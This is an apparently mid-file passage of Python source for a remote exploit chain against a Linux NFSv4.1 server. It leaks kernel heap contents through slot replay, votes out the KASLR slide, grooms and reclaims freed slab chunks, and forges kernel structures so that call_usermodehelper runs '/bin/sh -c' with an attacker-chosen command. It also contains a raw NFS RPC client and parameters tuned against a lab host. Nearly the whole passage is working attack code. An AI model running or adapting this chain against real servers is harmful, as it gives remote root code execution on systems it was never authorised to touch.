        return None if c is None else C2.is_conn(c, 0)

    def runs(self, min_len=3, ident=None):
        """Ascending runs of chunk indices holding live group_infos (of
        `ident` when given)."""
        out, cur = [], []
        for k in range(len(self.raw) // C64):
            st, who, _idx = self.gi(k)
            if st == "live" and (ident is None or who is ident):
                cur.append(k)
                continue
            out += [cur] if len(cur) >= min_len else []
            cur = []
        return out + ([cur] if len(cur) >= min_len else [])

    def at(self, addr):
        """64 bytes at an absolute page address (None when outside)."""
        k = self.index_of(addr)
        return None if k is None else self.chunk(k)

    def gi_at(self, addr):
        k = self.index_of(addr)
        return (None, None, None) if k is None else self.gi(k)


def pick_target(view, ident=None, min_run=3):
    """A/S/T from the longest run of >= min_run consecutive live group_infos
    (of `ident` when given); A is the lowest address so S/T stay live bait."""
    best = None
    for run in view.runs(min_run, ident):
        score = (len(run), -run[0])
        if best is None or score > best[0]:
            best = (score, run)
    if best is None:
        return None
    run = best[1][:min_run]
    a = view.addr(run[0])
    if a is None:
        return None
    return dict(A=a, S=a + C64, T=a + 2 * C64, run=run,
                gidx=[view.gi(k)[2] for k in run], view=view,
                page_base=view.page_base)


# ---------------------------------------------------------------------------
# window-base vote (CORRECTION 2: >= 2 agreeing votes, unique identities)
# ---------------------------------------------------------------------------
def vote_base(blob, idents, succ_off, min_votes=2):
    """Absolute address of blob[0].

    Anchor: a visible slot record's cr_group_info points at its group_info, the
    same chunk is visible in the next page, and its gids encode (session, slot
    index) -- unambiguous *because* of CORRECTION 2.  Two structural filters
    are applied as well: base & 0xFFF must equal window_mod(succ_off) and the
    next page must start on the 64-byte grid.  At least `min_votes` distinct
    (record, chunk) pairings from 2 distinct records must agree.
    """
    idents = [idents] if isinstance(idents, Ident) else list(idents)
    assert_unique_identities(idents)
    recs = slot_records(blob, idents)
    nxt = next_page_off(succ_off)
    votes, rejects = {}, []
    for r in recs:
        if not C2.canon(r["gi"]):
            continue
        for o in range(nxt, len(blob) - C64 + 1):
            d = decode_any(blob[o:o + C64], idents)
            if d is None or d[0] is not r["ident"] or d[2] != r["idx"]:
                continue
            base = r["gi"] - o
            if (base & 0xFFF) != window_mod(succ_off):
                rejects.append((r["o"], o, "base&0xfff"))
                continue
            if (base + nxt) % C64:
                rejects.append((r["o"], o, "next page off-grid"))
                continue
            votes.setdefault(base, set()).add((r["o"], o))
    info = dict(n=len(votes), pairs=0, records=0, rejects=rejects[:4],
                next_page_off=nxt, why="")
    if not votes:
        info["why"] = "no (record, chunk) vote"
        return None, info
    ranked = sorted(votes.items(),
                    key=lambda kv: (-len(kv[1]), -len({o for o, _ in kv[1]})))
    base, pairs = ranked[0]
    info.update(pairs=len(pairs), records=len({o for o, _ in pairs}))
    if len(ranked) > 1 and len(ranked[1][1]) == len(pairs):
        info["why"] = "two bases with %d vote(s) each" % len(pairs)
        return None, info
    if info["records"] < 2:
        info["why"] = "only one slot record votes"
        return None, info
    if info["pairs"] < min_votes:
        info["why"] = "%d vote(s), need %d" % (info["pairs"], min_votes)
        return None, info
    info["why"] = "ok"
    return base, info


def analyse_window(blob, idents, min_votes=2):
    """The whole P2 decision: geometry from the record run, base from the vote,
    and the two must agree on the anchor's page offset."""
    idents = [idents] if isinstance(idents, Ident) else list(idents)
    if len(blob) != NEXT_PAGE_LEN:
        return dict(ok=False, why="blob is %d bytes, not %d" % (len(blob), NEXT_PAGE_LEN))
    geo = geometry(blob, idents)
    if not grid_ok(geo["records"]):
        return dict(ok=False, why="slot records off the 0x60 grid", geo=geo)
    if not slot_page_off_ok(geo["succ_off"]):
        return dict(ok=False, why="%d records imply an impossible succ_off %d"
                    % (len(geo["records"]), geo["succ_off"]), geo=geo)
    if not arm_ok(geo["succ_off"]):
        return dict(ok=False, why="succ_off %#x is not a usable mid-page anchor "
                    "(%d slot record(s) above it, %d B of page+1, max %#x)"
                    % (geo["succ_off"], len(geo["records"]),
                       geo["next_page_bytes"], ARM_MAX_OFF), geo=geo)
    base, info = vote_base(blob, idents, geo["succ_off"], min_votes)
    if base is None:
        return dict(ok=False, why=info["why"], geo=geo, votes=info)
    voted_off = (base - 0x47) & 0xFFF
    if voted_off != geo["succ_off"]:
        return dict(ok=False, why="vote says succ_off %#x, the J grid says %#x "
                    "(a forged or missing slot record breaks the run)"
                    % (voted_off, geo["succ_off"]), geo=geo, votes=info, base=base)
    if not arm_ok(voted_off):
        return dict(ok=False, why="succ_off %#x is not a usable mid-page anchor"
                    % voted_off, geo=geo, votes=info, base=base)
    return dict(ok=True, why="ok", base=base, succ_off=voted_off, geo=geo,
                votes=info, nxt=next_page_off(voted_off),
                next_page_bytes=next_page_bytes(voted_off))


# ---------------------------------------------------------------------------
# slide vote (CORRECTION 3: pass 1 only)
# ---------------------------------------------------------------------------
SLIDE_MIN_HITS, SLIDE_RATIO = 10, 4
SLIDE_WIN = (S2.WIN_LO, S2.WIN_HI_BRIEF)


def vote_slide_strict(blobs, min_hits=SLIDE_MIN_HITS, ratio=SLIDE_RATIO,
                      confirm="auto"):
    """KASLR slide from the collected windows, pass 1 only.

    [0xffffffff80000000, 0xffffffffc0000000): no module pointer can appear
    there, so the scoreboard noise stays low; the last 19 slides (whose image
    runs past 0xffffffffc0000000) are deliberately not considered -- that
    second pass lets module pointers false-accept (measured 1.9%).
    """
    blobs = [blobs] if isinstance(blobs, (bytes, bytearray)) else list(blobs)
    blobs = [b for b in blobs if b]
    need(blobs, "no window to vote the slide on")
    slide, info = S2.vote_slide2_ex(blobs[0], win=SLIDE_WIN, min_hits=min_hits,
                                    ratio=ratio, confirm=confirm)
    how = "vote_slide2(pass1)"
    if slide is None and len(blobs) > 1:
        slide, info = S2.vote_union(blobs, win=SLIDE_WIN, min_hits=min_hits,
                                    ratio=ratio, confirm=confirm)
        how = "vote_union(pass1, %d windows)" % len(blobs)
    return slide, dict(how=how if slide is not None else "none",
                       slide=slide, window=SLIDE_WIN, min_hits=min_hits,
                       ratio=ratio, best=info.get("best"),
                       best_hits=info.get("best_hits", 0),
                       second=info.get("second", 0),
                       reason=info.get("reason", ""),
                       confirmed=info.get("confirmed"))


def assert_slide(slide):
    return C2.assert_slide(slide)


# ---------------------------------------------------------------------------
# free / reclaim planning (kept from remote_chain; route-aware)
# ---------------------------------------------------------------------------
def plan_forge_pairs(pairs, addrs):
    """Assign three disjoint (src,dst) vehicle pairs to the triple.  free_
    session_slots() walks se_slots[] ascending and the SLUB per-CPU freelist is
    LIFO, so the chunk with the lowest address needs the highest destination
    index; allocation (= OPEN) order is then A,S,T ascending."""
    if len(pairs) < 3:
        raise ValueError("need 3 disjoint (src,dst) pairs, have %d" % len(pairs))
    if len(set(addrs)) != 3:
        raise ValueError("duplicate target address")
    return [dict(name=name, addr=addr, src_idx=src, dst_idx=dst)
            for (src, dst), addr, name in zip(sorted(pairs, key=lambda p: p[1])[:3],
                                              sorted(addrs, reverse=True), "TSA")]


def reclaim_order(frees):
    """LIFO allocation order (= ascending address) for the OPEN spray."""
    return [f["name"] for f in reversed(frees)]


def repair_actions(targets, view, want, freed, max_repairs=6, name_of=None):
    """State machine for the re-leak loop.  Holding its layout -> nothing.  A
    live conn or a live group_info -> abort (a second kfree would be a double
    free / dangle).  Already freed -> abort (never free a chunk twice).
    Anything else -> one kfree + one OPEN."""
    name_of = name_of or (lambda n: n)
    acts = []
    for name in ("A", "S", "T"):
        addr = targets[name]
        data = view.at(addr)
        k = view.index_of(addr)
        kind = view.kind(k) if (data is not None and k is not None) else "absent"
        if data is not None and C2.chunk_matches(data, want[name], name_of(name)):
            continue
        if addr in freed:
            acts.append(dict(abort="%s@%#x already kfree'd (double free)"
                             % (name, addr)))
        elif kind == "conn":
            acts.append(dict(abort="%s@%#x is still a conn: the forge kfree "
                                   "missed, a second kfree would double free"
                             % (name, addr)))
        elif kind == "group_info":
            acts.append(dict(abort="%s@%#x holds a live group_info again "
                                   "(dangling reference)" % (name, addr)))
        elif len([a for a in acts if "kfree" in a]) >= max_repairs:
            acts.append(dict(abort="repair budget exhausted (%d)" % max_repairs))
        else:
            acts.append(dict(kfree=addr, open=name, why=kind))
    return acts


def free_route(name, kind, route="auto"):
    """CORRECTION 5: which kfree mechanism to use for a position.

    A conn chunk (A) has no owner slot, so it needs the cr_principal forge.
    S/T are group_infos, so their own slot frees them (one put_group_info()
    1 -> 0 -> groups_free(), no OOB copy).
    """
    need(route in ("auto", "own", "forge"), "unknown free_route %r", route)
    if route == "forge":
        return "forge"
    if name in ("S", "T") and kind in ("group_info", "gi_live", "ours_gi"):
        return "own"
    return "forge"


def disarm_tag():
    """Free-path safe, replay-proof successor state: gi=0 (kfree(NULL)),
    uid/gid 0xFFFFFFFE, datalen 0."""
    return C2.build_disarm()


def slot_ok_for_replay(s):
    """The full replay pre-condition set (tail_emp.slot_ok_for_replay)."""
    return (s["datalen"] == ARM_DATALEN and s["opcnt"] == 1
            and s["flags"] & 0x0F == C2.FLAG_ARMED and s["gi"] == GROUP_INFO
            and s["uid"] == 0xFFFFFFFF and s["status"] == REPLAY_STATUS)


def replay_candidates(status):
    """Seqids worth trying on the armed slot.  NEVER sl_seqid+1: that takes the
    non-replay path and put_group_info(GROUP_INFO) on the RO IDT page."""
    out = []
    for v in (model_seqid(status), C2.arm_seqid(status), 0):
        if v is not None and v not in out:
            out.append(v)
    return out


def store_is_page_safe(w_off, copy_len):
    """A store's OOB copy lands at w+0x47; it must not cross into the next
    physical page (that page is our target)."""
    return (w_off + 0x47 + copy_len) <= 0x1000


def find_writer(succ, offsets, target_off):
    """(writer, slot) such that Succ(writer) is the slot at page offset
    `target_off`; the writer is then necessarily at target_off - 0x60 and its
    copy must stay inside the slot page."""
    slots = [k for k, o in offsets.items() if o == target_off]
    if len(slots) != 1:
        return None, None
    pred = {k: w for w, k in succ.items() if k is not None}.get(slots[0])
    if pred is None or offsets.get(pred) != target_off - SLOT_STRIDE:
        return None, None
    if not store_is_page_safe(offsets[pred], ARM_COPY):
        return None, None
    return pred, slots[0]


def chain_from_succ(succ, anchor_idx, anchor_off, nslots=SLOTS_PER_PAGE):
    """Walk the discovered permutation from a calibrated node to label every
    slot with its page offset (0x60 * chain position)."""
    offsets, pred = {anchor_idx: anchor_off}, {k: w for w, k in succ.items() if k}
    for step in (+1, -1):
        cur, seen = anchor_idx, {anchor_idx}
        while True:
            nxt = succ.get(cur) if step > 0 else pred.get(cur)
            if nxt is None or nxt in seen or not 0 <= offsets[cur] + step * \
                    SLOT_STRIDE < 0x1000:
                break
            offsets[nxt] = offsets[cur] + step * SLOT_STRIDE
            seen.add(nxt)
            cur = nxt
    return offsets


def padding_identity(blob_a, succ_a, blob_b, succ_b):
    """Compare the 64 bytes of slab padding at the end of the slot page
    (0xFC0..0xFFF) between two windows.  The slab never allocates that
    padding, so an equal block ties both windows to the same physical page: an
    independent check of the arithmetic page base."""
    oa = SLOT_PAGE_USED - window_mod(succ_a)
    ob = SLOT_PAGE_USED - window_mod(succ_b)
    if oa < 0 or ob < 0 or oa + C64 > len(blob_a) or ob + C64 > len(blob_b):
        return None
    return blob_a[oa:oa + C64] == blob_b[ob:ob + C64]


def verify_arm_from_blob(blob, win_succ_off, t_off, pred):
    """CORRECTION 4, second half: read the armed slot's OWN record out of a
    window armed at a LOWER offset and check it against the model."""
    o = t_off - window_mod(win_succ_off)
    if o < 0 or o + SLOT_STRIDE > len(blob):
        return dict(visible=False, o=o)
    rec = parse_slot_bytes(blob[o:o + SLOT_STRIDE])
    out = dict(visible=True, o=o, rec=rec, replayable=slot_ok_for_replay(rec))
    for f in ("seqid", "status", "uid", "gid", "gi", "datalen", "opcnt", "flags"):
        out[f] = rec[f] == pred[f]
    out["all_match"] = all(out[f] for f in
                           ("seqid", "status", "uid", "gid", "gi", "datalen",
                            "opcnt", "flags"))
    return out


# ---------------------------------------------------------------------------
# connection-landing / lease helpers (CORRECTIONS 6 and 7)
# ---------------------------------------------------------------------------
def conn_cap(threads=8, factor=20, slack=3):
    """The per-xprt conn budget the landing loops must stay under."""
    return (threads + slack) * factor


def temp_conn_ok(used, threads=8, factor=20, slack=3):
    return used < conn_cap(threads, factor, slack)


LAND_MODES = ("fresh", "onesock", "both")


def land_plan(mode, attempts, threads=8, factor=20):
    """The ordered forms to try; `fresh` is the proven one, `onesock` the cheap
    one, `both` tries fresh first and falls back to one socket."""
    need(mode in LAND_MODES, "unknown land_mode %r", mode)
    order = {"fresh": ("fresh",), "onesock": ("onesock",),
             "both": ("fresh", "onesock")}[mode]
    return dict(order=order, attempts=attempts,
                cap=conn_cap(threads, factor),
                max_sockets=min(attempts, conn_cap(threads, factor)))


def prune_targets(created, keep):
    """Sessions to DESTROY so xpt_users is singleton again: every session we
    created on that transport except the one that owns the conn at A."""
    return [s for s in created if s != keep]


def keeper_due(t_last_renew, now, period):
    """CORRECTION 7: renew by replay at most every `period` seconds."""
    return t_last_renew is None or (now - t_last_renew) >= period


def next_seqid(seqid_map, sid, idx):
    """The seqid a store on slot idx must use: sl_seqid + 1, which is what the
    bookkeeping stores (priming leaves 2 for a slot whose sl_seqid is 1)."""
    return seqid_map.get((sid, idx), 1)


# ---------------------------------------------------------------------------
# layouts and the 19-field preflight (chain_fable/watch_agent_b2 variant)
# ---------------------------------------------------------------------------
def layout_A(links, cumh, nonce=0):
    """cn_persession/cn_xprt are kept from the live conn; u.list becomes the
    singleton head; the callback becomes call_usermodehelper_exec_work;
    cn_session is masked to its low 32 bits and a nonce sits at +0x34.
    `links` = dict(pers, persp, xp, ses) taken from the leaked conn."""
    b = bytearray(C64)
    head = links["xp"] + XPT_USERS_OFF
    C2.put64(b, C2.CN_PERS, links["pers"])
    C2.put64(b, C2.CN_PERS_PREV, links["persp"])
    C2.put64(b, C2.CN_XPRT, links["xp"])
    C2.put64(b, C2.CN_NX, head)
    C2.put64(b, C2.CN_PR, head)
    C2.put64(b, C2.CN_CB, cumh)
    C2.put64(b, C2.CN_SES, links["ses"] & 0xFFFFFFFF)
    C2.put32(b, 0x34, nonce & 0xFFFFFFFF)
    C2.put64(b, C2.CN_FLAGS, 0)
    return bytes(b)


def layout_S(t, sh, nonce=0):
    """chunk S = A+0x40 = sub_info+0x28, so SI_* - SI_PATH is the offset."""
    b = bytearray(C64)
    C2.put64(b, C2.SI_PATH - C2.SI_PATH, sh)          # 0x00 path
    C2.put64(b, C2.SI_ARGV - C2.SI_PATH, t)           # 0x08 argv
    C2.put64(b, C2.SI_ENVP - C2.SI_PATH, t + 0x18)    # 0x10 envp -> {NULL}
    C2.put64(b, 0x18, 0)                             # wait|retval = 0
    C2.put64(b, C2.SI_INIT - C2.SI_PATH, 0)           # 0x20 init
    C2.put64(b, C2.SI_CLEANUP - C2.SI_PATH, 0)        # 0x28 cleanup
    C2.put64(b, C2.SI_DATA - C2.SI_PATH, 0)           # 0x30 data
    C2.put64(b, 0x38, 0x530000000000 | (nonce & 0xFFFFFFFFFF))
    return bytes(b)


def layout_T(t, sh, cmd=CMD, nonce=0):
    """Measured variant (chain_fable/watch_agent_b2): argv[2] = T+0x24, a
    nonce byte at 0x23 keeps every owner name distinct and is not part of any
    argument."""
    if b"\x00" in cmd:
        raise ValueError("command contains NUL")
    if 0x24 + len(cmd) + 1 > C64:
        raise ValueError("command too long: %d (max 27)" % len(cmd))
    b = bytearray(C64)
    C2.put64(b, 0x00, sh)
    C2.put64(b, 0x08, t + 0x20)
    C2.put64(b, 0x10, t + 0x24)
    C2.put64(b, 0x18, 0)
    b[0x20:0x23] = b"-c\x00"
    b[0x23] = nonce & 0xFF
    b[0x24:0x24 + len(cmd)] = cmd
    b[0x24 + len(cmd)] = 0
    return bytes(b)


NONCE_FIELD = {"A": (0x34, 4), "S": (0x38, 8), "T": (0x23, 1)}


def chunk_matches(data, layout, name=None):
    """Content equality with the per-OPEN nonce field masked."""
    if data is None or len(data) < len(layout):
        return False
    b, e = bytearray(data[:len(layout)]), bytearray(layout)
    if name in NONCE_FIELD:
        o, n = NONCE_FIELD[name]
        b[o:o + n] = e[o:o + n] = bytes(n)
    return bytes(b) == bytes(e)


def layout_name(kind, tgt, links, slide, nonce, cmd=CMD):
    """The OPEN owner name for one position (a distinct 64-byte allocation)."""
    cumh = C2.KTEXT + slide + C2.CUMH_OFF
    sh = C2.KTEXT + slide + C2.SH_OFF
    if kind == "A":
        return layout_A(links, cumh, nonce)
    if kind == "S":
        return layout_S(tgt["T"], sh, nonce)
    return layout_T(tgt["T"], sh, cmd, nonce)


def preflight(a_chunk, s_chunk, t_chunk, a_addr, s_addr, t_addr, xp, slide, cmd,
              conn=None):
    """The 19-field pre-flight of phase 4, computed from the blob alone.
    Returns [(name, ok)]; assert_preflight() raises Refuse on any False."""
    cumh = C2.KTEXT + slide + C2.CUMH_OFF
    sh = C2.KTEXT + slide + C2.SH_OFF
    head = xp + XPT_USERS_OFF
    conn = conn or {}
    checks = [
        ("A.cn_xprt canonical", C2.canon(xp)),
        ("A.u.list.next == xp+0x1e0", q64(a_chunk, C2.CN_NX) == head),
        ("A.u.list.prev == xp+0x1e0", q64(a_chunk, C2.CN_PR) == head),
        ("A.u.callback == call_usermodehelper_exec_work",
         q64(a_chunk, C2.CN_CB) == cumh),
        ("A.cn_flags/sub_info->complete == 0", q64(a_chunk, C2.CN_FLAGS) == 0),
        ("A.cn_persession + cn_session kept",
         (q64(a_chunk, C2.CN_PERS) == conn.get("pers", q64(a_chunk, C2.CN_PERS))
          and q64(a_chunk, C2.CN_PERS_PREV) == conn.get("persp", q64(a_chunk, C2.CN_PERS_PREV))
          and (q64(a_chunk, C2.CN_SES) & 0xFFFFFFFF)
          == (conn.get("ses", q64(a_chunk, C2.CN_SES)) & 0xFFFFFFFF))),
        ("S.sub_info->path == /bin/sh", q64(s_chunk, 0x00) == sh),
        ("S.sub_info->argv == T", q64(s_chunk, 0x08) == t_addr),
        ("S.sub_info->envp == T+0x18", q64(s_chunk, 0x10) == t_addr + 0x18),
        ("S.wait|retval == 0", q64(s_chunk, 0x18) == 0),
        ("S.init == 0", q64(s_chunk, 0x20) == 0),
        ("S.cleanup == 0", q64(s_chunk, 0x28) == 0),
        ("S.data == 0", q64(s_chunk, 0x30) == 0),
        ("T.argv[0] == /bin/sh", q64(t_chunk, 0x00) == sh),
        ("T.argv[1] == T+0x20 (-c)", q64(t_chunk, 0x08) == t_addr + 0x20),
        ("T.argv[2] == T+0x24 (cmd)", q64(t_chunk, 0x10) == t_addr + 0x24),
        ("T.argv[3] == NULL == envp[0]", q64(t_chunk, 0x18) == 0),
        ("T[0x20:0x23] == -c", t_chunk[0x20:0x23] == b"-c\x00"),
        ("T[0x24:] == cmd + NUL", t_chunk[0x24:0x24 + len(cmd)] == cmd
         and t_chunk[0x24 + len(cmd)] == 0),
    ]
    return [(name, bool(ok)) for name, ok in checks]


PREFLIGHT_FIELDS = 19


def assert_preflight(*a, **kw):
    bad = [n for n, ok in preflight(*a, **kw) if not ok]
    need(not bad, "preflight failed: %s", bad)
    return True


# tunables (--params prints this table: name, default, provenance, why) --------
PARAM_SPEC = [
    ("arm_off", ARM_OFF_DEF, "measured",
     "armed slot page offset: 0x6c0 (watch_agent_b2.log v05: kcore MATCH, then "
     "root) or 0xde0 [MEASURE]; 0xf60 is refused (no slot record above it)"),
    ("arm_mode", "auto", "model",
     "auto|one|two: one = a single 100 B tag (CORRECTION 4); auto falls back "
     "to corrupt_tag+short_tag when the successor would not be replayable"),
    ("arm_verify_blob", True, "measured",
     "read the armed record back out of a lower window before trusting it"),
    ("maxresp_cached", MAXRESP_CACHED, "measured",
     "slot_bytes=(100-80)+72=92 -> kmalloc-96, 42 objects/page"),
    ("victim_slots", MAXREQS, "measured", "42 == maxreqs; one session fills one page"),
    ("victim_attempts", 3, "[MEASURE]",
     "victims per run: the page after the slot page must be ours"),
    ("target_attempts", 2, "[MEASURE]", "re-leaks before giving up on one victim"),
    ("discovery_rounds", 1, "measured",
     "31/42 pairs per round (aimed_inst1_marker.log:5,17)"),
    ("anchor_attempts", 8, "[MEASURE]", "arm+replay tries to get a window-base vote"),
    ("anchor_min_votes", 2, "measured",
     "SPEC2 2.1: >=2 agreeing votes from >=2 records (CORRECTION 2)"),
    ("groom", "gi", "[MEASURE]", "adjacency groom: none|conns|gi|both"),
    ("groom_conns", 64, "[MEASURE]", "BIND_CONN_TO_SESSION transports"),
    ("groom_gi_sessions", 2, "[MEASURE]",
     "42-slot sessions primed with 14-gid creds (bait pages)"),
    ("vehicles", 4, "measured", "created BEFORE the first free (each one allocs a conn)"),
    ("vehicle_slots", 12, "measured",
     "slots per vehicle session (0-gid creds -> kmalloc-8)"),
    ("land_mode", "fresh", "measured",
     "fresh|onesock|both: 1..62 fresh sockets (proven) or CREATE_SESSION(1) on "
     "one socket then prune to a singleton (CORRECTION 6)"),
    ("conn_land_attempts", 62, "measured",
     "watch_agent_b2.log hunt: a conn landed after 1 socket; 62 slots/page"),
    ("nfsd_threads", 8, "measured", "lab/README.md: 8 nfsd threads"),
    ("temp_conn_cap", 20, "measured",
     "temp-conn guard: at most (threads+3)*20 sessions per xprt"),
    ("free_route", "auto", "measured",
     "auto|own|forge: own-slot free for S/T (CORRECTION 5), forge for A"),
    ("reclaim_opens", 160, "measured", "chain_fable used <=160 single OPENs"),
    ("reclaim_rounds", 3, "measured", "re-leak/repair passes over A,S,T"),
    ("max_repairs", 6, "[MEASURE]", "reclaim repair count per position"),
    ("releak_every", 8, "measured", "single OPENs between two re-leaks during the spray"),
    ("armed_budget", 60.0, "measured",
     "seconds the leak slot may stay armed (client lease 90 s)"),
    ("renew_period", 50.0, "measured",
     "renew the armed window by REPLAY every <=60 s (CORRECTION 7)"),
    ("slide_min_hits", SLIDE_MIN_HITS, "measured",
     "audit: the pass-1 slide vote needs >=10 hits"),
    ("slide_ratio", SLIDE_RATIO, "measured", "audit: best >= 4 * second"),
    ("proof_wait", 30.0, "measured", "seconds to poll the proof file after the trigger"),
    ("datalen", ARM_DATALEN, "measured", "forged sl_datalen = window size"),
    ("park", True, "measured",
     "abort-to-park: fork a keeper for fd X instead of closing it (SPEC2 I3)"),
    ("export", EXPORT, "measured", "lab export tuple (lab/README.md)"),
    ("proof", PROOF, "measured", "file the helper writes into the export"),
    ("cmd", CMD, "measured", "helper command, <=20 bytes (the layout_T limit)"),
    ("no_trigger", False, "n/a", "stop before close(X)"),
]
PARAM_NAMES = tuple(n for n, _d, _p, _s in PARAM_SPEC)


def make_params(host=None, port=2049, **kw):
    """A plain namespace over PARAM_SPEC (unknown keys are rejected)."""
    bad = [k for k in kw if k not in PARAM_NAMES]
    if bad:
        raise TypeError("unknown parameter(s) %s" % bad)
    p = argparse.Namespace(host=host, port=port)
    for name, default, _prov, _note in PARAM_SPEC:
        setattr(p, name, kw.get(name, default))
    return p


# ---------------------------------------------------------------------------
# transport
# ---------------------------------------------------------------------------
class Transport:
    """One NFSv4.1/TCP connection.  Tolerant: an error compound status still
    returns the reply body (a replayed slot carries nfserr_replay_cache)."""

    def __init__(self, host, port, stats, kind="ctl", timeout=25.0):
        self.s = socket.create_connection((host, port), timeout=10.0)
        self.s.settimeout(timeout)
        self.xid = 0x60000000 + (os.getpid() & 0xFFF) * 8
        self.stats, self.kind, self.closed = stats, kind, False
        self.full = b""

    def call(self, body, cred=None, label="rpc"):
        if self.closed:
            raise Abort("transport already closed")
        self.xid = (self.xid + 1) & 0x7FFFFFFF
        msg = rpc_msg(self.xid, body, cred if cred is not None else cred_null())
        self.s.sendall(p32(0x80000000 | len(msg)) + msg)     # last-fragment bit
        self.stats[label] = self.stats.get(label, 0) + 1
        return self.recv()

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                return None, b"", b""
            n = struct.unpack(">I", h)[0]
            last, n, part = bool(n & 0x80000000), n & 0x7FFFFFFF, b""
            while len(part) < n:
                got = self.s.recv(n - len(part))
                if not got:
                    return None, b"", b""
                part += got
            data += part
        self.full = data
        if len(data) < 24 or data[4:8] != p32(1) or data[8:12] != p32(0):
            return "rpc_reject", b"", data
        off = 20 + ((struct.unpack(">I", data[16:20])[0] + 3) // 4) * 4
        if off + 4 > len(data):
            return None, b"", data
        if d32(data, off) != 0:
            return "accept_stat_%d" % d32(data, off), b"", data
        return d32(data, off + 4), data[off + 4:], data

    def shutdown_write(self):
        try:
            self.s.shutdown(1)          # SHUT_WR: EOF, not a reset
        except OSError:
            pass

    def close(self):
        if not self.closed:
            self.closed = True
            try:
                self.s.close()
            except OSError:
                pass


class Client:
    """One transport plus the sessions it registered on it."""

    def __init__(self, host, port, stats, tag="c0"):
        self.t = Transport(host, port, stats, tag)
        self.cid, self.seq, self.csseq = None, 1, 0
        self.sids = []

    def call(self, ops, tag=b"", cred=None, label="rpc"):
        return self.t.call(compound(tag, ops), cred=cred, label=label)

    def exchange_id(self):
        st, body, _f = self.call([p32(OP_EXCHANGE_ID)
                                  + p64(int.from_bytes(os.urandom(8), "big"))
                                  + opaque(b"rc-" + os.urandom(7).hex().encode())
                                  + p32(0) + p32(0) + p32(0)], label="exchange_id")
        st2, ops = walk(body)
        need(bool(ops) and not ops[0][1], "EXCHANGE_ID failed (%s/%s)", st, st2)
        self.cid = struct.unpack_from(">Q", body, ops[0][2])[0]
        return self.cid

    def create_session(self, cached, maxreqs, label="create_session"):
        if self.cid is None:
            self.exchange_id()
        self.csseq += 1
        st, body, _f = self.call([build_create_session(self.cid, self.csseq,
                                                       cached, maxreqs)], label=label)
        st2, ops = walk(body)
        need(bool(ops) and not ops[0][1], "CREATE_SESSION(cached=%d,maxreqs=%d) "
             "failed (%s/%s)", cached, maxreqs, st, st2)
        o = ops[0][2]
        sid = body[o:o + 16]
        self.sids.append(sid)
        return sid, d32(body, o + 36), d32(body, o + 44)

    def sequence(self, sid, seqid, cachethis, slot, tag=b"", cred=None, label=None):
        st, body, full = self.call([op_sequence(sid, seqid, cachethis, slot)],
                                   tag=tag, cred=cred,
                                   label=label or ("store" if cachethis else "seq"))
        return walk(body)[0], body, full

    def destroy(self, sid):
        """One-op DESTROY_SESSION on this transport."""
        st, body, _f = self.call([p32(OP_DESTROY) + sid], label="destroy")
        need(walk(body)[0] in (0, None) or walk(body)[0] == 0,
             "DESTROY_SESSION failed (%s)", walk(body)[0])
        if sid in self.sids:
            self.sids.remove(sid)
        return walk(body)[0]

    def keepalive(self, carrier):
        """Renew the lease of the session the pre-arm chain rides on."""
        self.seq += 1
        return self.sequence(carrier, self.seq, 0, 0, label="keepalive")[0]

    def export_fh(self, carrier):
        self.seq += 1
        _st, body, _f = self.call([op_sequence(carrier, self.seq, 0, 0),
                                   p32(OP_PUTROOTFH)]
                                  + [p32(OP_LOOKUP) + opaque(x) for x in EXPORT]
                                  + [p32(OP_GETFH)], cred=cred_unix(0, 0),
                                  label="export_fh")
        fh = next((body[o + 4:o + 4 + d32(body, o)] for n, s, o in walk(body)[1]
                   if n == OP_GETFH and not s), None)
        need(fh is not None, "export %r not found", b"/".join(EXPORT))
        return fh

    def lookup_fh(self, carrier, dirfh, name):
        self.seq += 1
        _st, body, _f = self.call([op_sequence(carrier, self.seq, 0, 0),
                                   p32(OP_PUTFH) + opaque(dirfh),
                                   p32(OP_LOOKUP) + opaque(name),
                                   p32(OP_GETFH)], cred=cred_unix(0, 0),
                                  label="lookup_fh")
        return next((body[o + 4:o + 4 + d32(body, o)] for n, s, o in walk(body)[1]
                     if n == OP_GETFH and not s), None)

    def open_fh(self, carrier, fh, clid, owner):
        """OPEN(CLAIM_FH); a zero-gid AUTH_UNIX cred keeps the request's only
        kmalloc-64 object the 64-byte owner name."""
        self.seq += 1
        _st, body, _f = self.call([op_sequence(carrier, self.seq, 0, 0),
                                   p32(OP_PUTFH) + opaque(fh),
                                   op_open(clid, owner)],
                                  cred=cred_unix(0, 0), label="open")
        st, ops = walk(body)
        return st, next((body[o:o + 16] for n, s, o in ops
                         if n == OP_OPEN and not s), None)

    def wait_grace(self, carrier, fh, clid, tries=40, delay=5.0):
        """NFSv4 grace: OPEN answers NFS4ERR_GRACE (10013) until it is over."""
        for k in range(tries):
            if self.open_fh(carrier, fh, clid, b"grace-%02d" % k)[0] != E_GRACE:
                return k
            time.sleep(delay)
        raise Abort("grace period did not end after %d polls" % tries)

    def reclaim_complete(self, carrier):
        self.seq += 1
        return self.sequence(carrier, self.seq, 0, 0, label="reclaim_complete")[0]


def read_proof(host, port, stats, name=PROOF):
    """Read the proof file through a *fresh* client: the armed session and the
    control transport are never touched by the trigger path."""
    c = Client(host, port, stats, "proof")
    try:
        carrier, _c, _m = c.create_session(MAXRESP_CACHED, 4)
        c.reclaim_complete(carrier)
        fh = c.lookup_fh(carrier, c.export_fh(carrier), name)
        if not fh:
            return None
        _st, sid = c.open_fh(carrier, fh, c.cid, b"proof")
        if not sid:
            return None
        c.seq += 1
        _st2, body, _f = c.call([op_sequence(carrier, c.seq, 0, 0), op_read(sid)],
                                cred=cred_unix(0, 0), label="read")
        return b"".join(body[o + 8:o + 8 + d32(body, o + 4)]
                        for n, s, o in walk(body)[1] if n == OP_READ and not s)
    except (OSError, Abort, C2.Refuse):
        return None
    finally:
        c.t.close()


# ---------------------------------------------------------------------------
# the chain
# ---------------------------------------------------------------------------
class Chain:
    """The state machine.  Every irreversible step is preceded by a fresh
    re-leak (a replay, which also renews the lease); a failed gate raises
    chain2.Refuse and the run disarms and parks fd X."""

    def __init__(self, p, log=print):
        self.p, self._log = p, log
        self.stats, self.t0 = {}, time.time()
        self.rd = dict(phases={}, windows=0, rpc={}, notes=[], risks=[], pass_=False)
        self.cn = Client(p.host, p.port, self.stats, "ctl")
        self.clid = self.carrier = self.fh = self.dirfh = self.vsid = None
        self.victims = []        # abandoned victims: never destroyed (SPEC2 I1)
